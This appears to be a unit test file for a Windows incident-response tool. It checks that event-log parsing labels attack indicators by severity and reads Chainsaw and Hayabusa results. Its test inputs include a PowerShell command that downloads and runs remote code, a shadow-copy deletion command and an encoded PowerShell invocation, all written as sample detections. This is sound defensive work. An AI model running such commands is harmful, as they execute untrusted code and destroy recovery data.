import csv, os, sys, tempfile, unittest
from unittest import mock
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import forensics_master_FINAL as M
from ufir import fastevtx
S, L, C, P = "Microsoft-Windows-Security-Auditing", "Microsoft-Windows-Eventlog", "Service Control Manager", "Microsoft-Windows-PowerShell"

def found(prov, eid, **d):
    x = f'<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="{prov}"/><EventID>{eid}</EventID><TimeCreated SystemTime="2026-01-04 10:00:00"/><Computer>h</Computer></System><EventData>' + "".join(f'<Data Name="{k}">{v}</Data>' for k, v in d.items()) + "</EventData></Event>"
    class Fake:
        def __init__(self, _): pass
        def __enter__(self): return self
        def __exit__(self, *_): pass
        def records(self): yield mock.Mock(xml=lambda: x)
    with mock.patch.object(fastevtx, "Evtx", Fake): return [f["sev"] for f in M._parse_single_evtx("x.evtx") if f["type"] == "EVTX"]

class Windows(unittest.TestCase):
    def test_attacks_are_flagged(self):
        for want, a, d in (("CRITICAL", (L, 104), {}), ("CRITICAL", (L, 1102), {}), ("HIGH", (S, 4720), dict(TargetUserName="evil")), ("MEDIUM", (S, 4625), {}),
                           ("HIGH", (C, 7045), dict(ServiceName="x", ImagePath=r"C:\Users\Public\a.exe")), ("HIGH", (C, 7045), dict(ServiceName="x", ImagePath="%COMSPEC% /c echo")),
                           ("HIGH", (P, 4104), dict(ScriptBlockText="IEX (New-Object Net.WebClient).DownloadString('http://x')")), ("CRITICAL", (S, 4688), dict(CommandLine="vssadmin delete shadows /all"))):
            self.assertEqual(found(*a, **d), [want], (a, d))
    def test_normal_use_is_quiet(self):
        for a, d in ((("Microsoft-Windows-Kernel-Cache", 104), {}), (("Microsoft-Windows-EventSystem", 4625), {}), ((P, 4104), dict(ScriptBlockText="Write-Host 1")), ((C, 7045), dict(ServiceName="pmem", ImagePath=r"C:\Users\a\AppData\Local\Temp\pme1.tmp"))):
            self.assertEqual(found(*a, **d), [], (a, d))
        self.assertEqual(found(P, 4104, ScriptBlockText="Invoke-Expression $x"), ["MEDIUM"]); self.assertEqual(found(P, 4104, ScriptBlockText="powershell -enc AAAA"), ["HIGH"])
        self.assertEqual(found(C, 7045, ServiceName="Gaming", ImagePath=r'"C:\Program Files\x\y.exe"'), ["MEDIUM"])
    def test_chainsaw_uses_the_level_of_the_rule(self):
        d = tempfile.mkdtemp(); f = os.path.join(d, "a.csv")
        for n, l in (("Logoff", "informational"), ("Bad Tool", "critical"), ("Odd", "medium")): open(os.path.join(d, n + ".yml"), "w").write(f"title: {n}\nlevel: {l}\n")
        with open(f, "w", newline="") as h: csv.writer(h).writerows([["timestamp", "detections"], ["2026-01-04", "Logoff"], ["2026-01-04", "Odd;Bad Tool"], ["2026-01-04", "Odd"]])
        r = M.win_new_results(); M._parse_chainsaw_csv(f, r, M._rule_levels(d)); self.assertEqual([len(r[k]) for k in ("critical", "high", "medium")], [1, 0, 1]); self.assertEqual(len(r["chainsaw"]), 3)
    def test_hayabusa_short_level_names(self):
        f = os.path.join(tempfile.mkdtemp(), "h.csv")
        with open(f, "w", newline="") as h: csv.writer(h).writerows([["Timestamp", "RuleTitle", "Level"], *[["2026-01-04", "Rule " + l, l] for l in ("crit", "high", "med", "low", "info", "critical")]])
        r = M.win_new_results(); M._parse_hayabusa_csv(f, r); self.assertEqual([len(r[k]) for k in ("critical", "high", "medium")], [2, 1, 1])
if __name__ == "__main__": unittest.main()
